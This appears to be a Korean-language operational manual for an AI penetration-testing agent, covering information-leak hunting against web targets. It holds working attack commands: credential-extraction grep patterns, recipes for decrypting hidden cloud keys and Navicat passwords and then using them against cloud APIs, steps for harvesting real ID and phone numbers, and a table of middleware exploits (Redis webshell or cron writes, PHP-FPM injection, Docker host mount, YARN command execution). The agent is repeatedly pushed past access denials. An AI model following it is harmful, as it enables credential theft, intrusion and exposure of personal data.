> 쓰는지 여부는 오직 `~/.grok/rules/vuln-report-format.md`만 따른다. 이 글에서 테스트: 버전/프레임워크/health/계정·비밀번호 없는 셸/지문 → 전체 계정·비밀번호, 키, 주체 간 업무 데이터를 계속 파낸다. 계정·비밀번호/클라우드 키/token을 복사했다면: 반드시 가짜 값과 대조하고, 키 식별 도구로 신원이나 목록을 끌어낸 뒤, 운영에 영향 없는 읽기 전용 예시를 쳐서야 제출한다. 휴대폰 번호 암·복호화 키는 쓰지 않는다.
> 구조: 이 글은 짧아서 통째로 열어도 된다. 미들웨어 포트는 보이면 그때 친다(§5). 모든 사이트에서 먼저 포트를 스캔하는 것은 아니다.

# 정보 유출 테스트 매뉴얼

## 1. 흔한 유출 지점

### 1.1 인터페이스 응답 필드가 너무 많음

```bash
# 로그인/사용자 정보 인터페이스가 민감 필드를 반환하는지 테스트
curl "https://target.com/api/user/info" \
  -H "Authorization: Bearer $TOKEN" | python3 -m json.tool

# 관심 필드:
# password, passwordHash, salt
# idCard, bankCard, realName
# phone (마스킹되지 않음), email
# secretKey, apiKey, token
# internal fields: is_admin, role, balance_internal
```

### 1.2 오류 정보 유출

```bash
# 잘못된 형식의 요청을 보내 오류 유발
curl "https://target.com/api/user?id='"
curl "https://target.com/api/user?id[]=1"

# 응답에서 주목할 항목:
# 데이터베이스 오류(SQL 문 노출)
# Stack trace(코드 경로 노출)
# 내부 IP 주소
# 프레임워크/버전 정보
```

---

## 2. 파일/디렉터리 유출

### 2.1 흔한 민감 경로

```bash
# 개발 잔여 파일
/.git/config
/.git/HEAD
/.svn/entries
/.DS_Store
/.env
/.env.local
/.env.production
/config.php
/config.yml
/application.properties
/application.yml
/web.config

# 백업 파일
/index.php.bak
/index.php~
/backup.zip
/backup.tar.gz
/www.zip
/site.tar.gz
/db.sql
/database.sql

# API 문서 (인터페이스 목록 유출 가능)
/swagger-ui.html
/api-docs
/v2/api-docs
/swagger.json
/openapi.json
/doc.html
/redoc

# 모니터링/운영 엔드포인트
/actuator
/actuator/env
/actuator/mappings
/actuator/beans
/metrics
/health
/info
```

### 2.2 자동 스캔

```bash
# ffuf 일괄 탐지
ffuf -u "https://target.com/FUZZ" \
  -w sensitive_paths.txt \
  -mc 200,301,302,403 \
  -t 30 -o leaks.json -of json

# ffuf 결과에서 403 필터링 (내용이 있을 수 있으나 차단됨, 심층 분석 가치 있음)
cat leaks.json | python3 -c "
import json, sys
data = json.load(sys.stdin)
for r in data['results']:
    print(f\"{r['status']} {r['url']} ({r['length']} bytes)\")
"
```

---

## 3. JS 파일 정보 유출

```bash
# JS 파일에서 민감 정보 추출
# 모든 JS 다운로드 후 검색:
grep -rE "(apiKey|api_key|secret|password|token|ak|sk)\s*[=:]\s*['\"][^'\"]{8,}" *.js

# AK/SK 유출(클라우드 서비스 자격 증명)
grep -E "AKID[A-Za-z0-9]{16,}" *.js       # 클라우드 벤더 AK 접두사
grep -E "LTAI[A-Za-z0-9]{16,}" *.js       # 클라우드 벤더 AK 접두사
grep -E "AKIA[A-Za-z0-9]{16,}" *.js       # AWS
grep -E "[a-zA-Z0-9+/]{40}=" *.js         # Base64 키로 의심됨

# GitHub PAT(문서/커뮤니티 사이트는 기여자 플러그인 키를 bundle에 넣는 경우가 많음)
grep -oE "ghp_[A-Za-z0-9]{20,}" *.js
grep -oE "github_pat_[A-Za-z0-9_]{20,}" *.js

```

### 3.1 문서 사이트 GitHub PAT

오픈소스 문서/커뮤니티 프런트엔드가 GitHub org, 기여자, star 수를 가져오기 위해 `ghp_` / `github_pat_`를 번들 JS에 종종 넣습니다.

로그인하지 않고 JS에서 추출:

```bash
curl -s "https://api.github.com/user" -H "Authorization: token $PAT"
# 대조: 헤더가 없으면 401이어야 함
curl -s "https://api.github.com/user/repos?affiliation=owner&per_page=5" -H "Authorization: token $PAT"
```

산정 기준: me가 실제 사람의 login/이름이고, 해당 계정 저장소에 `permissions.admin=true`이면(이 GitHub 계정으로 사용할 수 있음) 그렇게 계산합니다. 공식 org 저장소에 pull만 있더라도 개인 저장소 admin 권한도 위험 요소에 포함해야 합니다.

오탐 포인트: 키가 이미 폐기됨; `/user` 401; 단지 GitHub App 설치 토큰으로 공개 org를 읽는 경우. 키의 실제 값은 정식 보고서에만 넣고 이 글에는 넣지 않습니다.

### viewer JS XOR 숨긴 오브젝트 스토리지 영구 키 (짧은 표에 포인터 있음)

확인: 랜딩 페이지/viewer JS에 `usePrivateCode`(또는 같은 종류의 함수명)가 있으며, `COS_TOKEN`의 SECRET_ID/SECRET_KEY는 평문 AKID가 아니다. 인코딩: 앞 16개 문자를 반복 XOR 키로 사용하고, 뒤에 이어지는 hex 부분을 풀어야 영구 AK/SK가 된다. `AKID`만 grep하면 키가 없는 것으로 간주한다.

타격(비로그인): 복호화 후 `클라우드 STS 인터페이스` **GetCallerIdentity**에 서명하고, 이어서 `클라우드 CAM 인터페이스` **GetUserAppId**. ListBuckets 403에서 멈추지 말 것.

산출: AccountId/Uin/AppId를 질의해 냄. 장기 키이며, 몇 분 만료되는 임시 티켓이 아님.

가짜 포인트: 복호화 후 클라우드 API 호출 시 AuthFailure; `exampleValue`는 `hello_world` 플레이스홀더로 복호화됨. 키 실값은 정식 보고서에만 넣고 본문에는 넣지 않음. 단일 사이트에서 안 걸렸다고 짧은 표의 이 행을 삭제하지 않음.

### 관리 콘솔 JS에 CI 저장소 키 하드코딩 (짧은 표에 포인터 있음)

확인: 관리 콘솔 프런트엔드 JS에 CI의 `pipelineId` + base64 `auth`가 하드코딩되어 있고, 비로그인 trigger 엔드포인트도 있다.

공격(비로그인): auth를 베껴 `Git 호스팅 공개 인터페이스` open-api `DescribeMyDepots`를 호출; 이 사이트 trigger는 대조용일 뿐이다.

성공으로 인정: 다른 팀의 프라이빗 저장소 이름/HttpsUrl/ProjectId를 열거하거나, 키 scope에 `depot_read`가 포함되고 오픈 인터페이스가 해당 키를 인정하는 경우.

오탐 사유: 키 만료; 저장소가 공개됨; trigger만 제품 오프라인을 반환했고 키가 여전히 프라이빗 저장소를 나열할 수 있음을 증명하지 못함. 키 실제 값은 정식 보고서에만 넣고 이 글에는 넣지 않음. 단일 사이트에서 적중하지 않아도 짧은 표의 이 행은 삭제하지 않음.

### 문서 chunk 안의 실제 자격 증명 샘플(짧은 표에 포인터 있음)

확인: 오픈 플랫폼 문서 센터; 페이지 문서/분류 엔드포인트는 401; 진입점 script에 DocPage가 동적으로 `import()`하는 `technical-document`(또는 동종 문서 chunk)가 있음. 「디버깅 문서에 AppSecret 하드코딩」한 그 행은 아님.

공격(비로그인): 문서 API 401에서 멈추지 마라. 홈페이지 script → DocPage `import()` → 문서 chunk를 따라가라. 샘플 요청/응답 패킷에서 신분증, 휴대폰, 이름을 뽑아라. 체크섬을 통과해야만 다음으로 진행하라.

성공으로 계산: 체크섬을 통과한 신분증 + 이름/휴대폰이 사람과 맞아떨어짐.

가짜 포인트: 장싼/110101 자리표시자; 체크 디지트가 틀린 꾸며낸 번호; 빈 `appliIdNo` 템플릿; 공개 제품 설명서만 있고 샘플 메시지는 없음. 단일 사이트에서 적중하지 않았다고 단축표의 이 행을 삭제하지 않음. 신분증 실제 값은 정식 보고서에만 기재.

### 익명으로 받은 서명 패키지 안의 연결 설정(짧은 표에 포인터가 있음)

확인: 기업 소프트웨어 센터를 사람이 열면 로그인 페이지; 별도로 서명 URL을 발급하는 객체 스토리지 엔드포인트는 Cookie 불필요; 또는 동일 사이트 `/download/`+소프트웨어 파일명은 Cookie 불필요; 압축 패키지 안은 Navicat `ncx`(연결 이름, Host, 계정, `SavePassword` 암호문). 홈페이지가 302로 로그인 벽으로 갈 때, **302 응답 본문에 인라인된 서명 URL 발급 함수도 입구로 간주하라**, 착지 로그인 페이지만 보지 마라.

공격(비로그인): 서명 URL 발급 엔드포인트에서 서명된 URL을 꺼내고, Range GET으로 실제 zip을 받아라. **서명 URL 발급이 없거나/로그인이 필요해도 멈추지 마라**: 302 본문 또는 홈페이지 소프트웨어 목록의 파일명으로, 동일 사이트 `GET /download/{파일명}`을 바로 호출하라(파일명을 대충 넣으면 흔히 302로 홈페이지에 돌아가고, 이름이 맞아야 200). `*.ncx`를 풀어라. Password는 Navicat 12 고정 키 `libcckeylibcckey`, IV `libcciv libcciv`로 AES-128-CBC를 수행하고 PKCS7을 제거하라.

산정: 내부망 DB Host+계정+평문 비밀번호. 키 실제 값은 정식 보고서에만 기재.

오탐 지점: 패키지에는 공개 클라이언트만 있고 연결 설정은 없음; 암호문을 풀 수 없음. 단일 사이트가 미탐이어도 단축 표의 이 행은 삭제하지 않음.

### 분산 파일 master 비인가 사용자 키(단축 표에 포인터 있음)

확인: 공인망 HTTP `/version`에서 `"Model":"master"` 출력(분산 파일 클러스터). 관리 포트에는 로그인하지 말 것.

공격(비로그인):

1. `GET /user/list`로 `access_key`+`secret_key` 획득
2. 대조: 가짜 16자리 ak로 `GET /user/akInfo?ak=` 호출 시 `access key not exists`여야 함; 실제 ak는 `user_id`/user_type를 조회
3. `GET /admin/getVol?name=`로 타 사용자 업무 볼륨(Owner / InodeCount) 확인

산정: 완전한 AK/SK이며 실제 키로 신원/타 사용자 업무 볼륨을 조회함.

가짜 포인트: 버전/클러스터 이름만 나오고 키는 없음; list 비어 있음; 진짜 키와 가짜 키가 같은 문장에 있음; 오직 자신의 빈 테스트지만 있음. 키의 실제 값은 정식 보고서에만 넣고, 이 글에는 넣지 않는다. 단일 사이트에서 적중하지 않았다고 짧은 표의 이 행을 삭제하지 않는다.

```bash
# 내부망 주소 유출
grep -oE "192\.168\.[0-9]{1,3}\.[0-9]{1,3}" *.js
grep -oE "10\.[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}" *.js
grep -oE "172\.(1[6-9]|2[0-9]|3[01])\.[0-9]{1,3}\.[0-9]{1,3}" *.js
```

---

## 4. 특수 인터페이스 누출

### 4.1 페이지네이션 인터페이스 범위 초과

```bash
# 큰 페이지 번호로 전체 데이터 조회
?page=99999&pageSize=1000
?offset=0&limit=99999

# 내보내기 API에 개수 제한 없음
/api/export/users?format=csv
/api/export/orders?startTime=2020-01-01&endTime=2026-01-01
```

### 4.2 검색 인터페이스 와일드카드

```bash
# 퍼지 검색으로 전체 데이터 조회
?keyword=%         # URL 인코딩된 %, SQL LIKE 와일드카드
?keyword=*
?keyword=.         # 일부 시스템
?q=               # 빈 검색은 전체 반환
```

### 4.3 GraphQL 인트로스펙션

```bash
# GraphQL 인터페이스가 schema 유출
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { types { name fields { name } } } }"}'

# 전체 schema 반환 시 → 미공개 인터페이스와 필드가 유출될 수 있음
```

---

## 5. 미들웨어 포트를 발견했을 때 어떻게 공격할까

> **보고 나서만 친다.** 모든 사이트에서 먼저 nmap으로 전체 포트를 스캔하지 않는다. FOFA/사이트 진입/응답 헤더에서 이미 이러한 포트나 콘솔이 드러난 경우에만 표에 따라 진행한다. 뚫리면 `vuln-report-format`에 따라 기록한다; health/버전 껍데기는 계속 계정/비밀번호를 따라가며, PONG에서 멈추지 않는다.

| 무엇을 보면 | 어디를 치나 | 무엇이 나오면 성공인가 | 가짜 포인트 / 어디로 돌리나 |
|--------|------|------------|-------------|
| `:6379` Redis, 비밀번호 없이 `PING`→`PONG` | webshell / crontab / `authorized_keys` 작성 (디렉터리는 실제 web root 또는 cron이어야 함). SSRF로 이 포트에 도달하면 `gopher://` 사용, `ssrf-test.md` 참조 | 명령이 실행되거나 비즈니스 DB를 읽음 | `requirepass` 있음; `CONFIG`가 rename됨; `PING`만 가능 |
| `:873` rsync 익명 `rsync host::`로 모듈 나열 | 비즈니스 파일 다운로드; 모듈이 쓰기 가능하면 cron 작성 가능 여부 확인 | 키/비즈니스 데이터 확보 | 빈 모듈; 읽기 전용이고 전부 공개 정적 파일 |
| `:9000` PHP-FPM/FastCGI 직접 노출 | FastCGI 패킷으로 기존 `.php` 공격 (`PHP_VALUE=auto_prepend_file=php://input`). SSRF에는 gopherus fastcgi 사용 | 지정한 PHP가 실행됨 | Unix socket만 존재, 외부 9000이 FPM이 아님 |
| `:8009` AJP | Ghostcat으로 `/WEB-INF/web.xml` 읽기. `path-traversal-lfi-test.md` §21 참조 | web.xml / class 읽음 | `secretRequired`; 포트가 AJP가 아님 |
| `:8088` Hadoop YARN UI | `POST /ws/v1/cluster/apps/new-application` 후 `commands`가 포함된 app 제출 | 클러스터에서 당신의 명령이 실행됨 | UI 로그인 벽만 있음; 제출 시 401 |
| `:2375` Docker API | `GET /v1.24/containers/json`; create 가능하면 `/:/host` 마운트 | 컨테이너 나열 또는 호스트 파일 읽음 | TLS 2376에 클라이언트 인증서 없음; version만 가능 |
| `/h2-console` | JDBC URL JNDI 또는 `CREATE ALIAS`. `jndi-injection-test.md`「H2 Console」 참조 | 명령이 실행됨 | 로컬에서만 열 수 있음 |

공인망에서 직접 치는 것과 SSRF로 내부망을 치는 것은 같은 sink 집합이며, 차이는 입구뿐이다. 이런 포트가 없으면 이 표 때문에 스캔하지 않는다.
